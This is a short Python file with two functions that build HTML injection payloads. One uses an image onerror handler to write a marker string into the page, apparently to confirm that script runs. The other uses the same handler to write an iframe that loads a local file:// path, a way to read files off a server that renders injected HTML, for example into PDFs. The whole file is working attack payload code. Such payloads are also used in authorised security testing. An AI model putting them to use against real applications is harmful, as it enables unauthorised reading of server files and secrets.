def script_marker_payload(marker):
    return "<img src='x' onerror=\"document.write('" + marker + "')\" />"

def local_file_iframe_payload(path):
    return "<img src='x' onerror=\"document.write('<iframe src=file://" + path + " width=850 height=1050></iframe>')\" />"
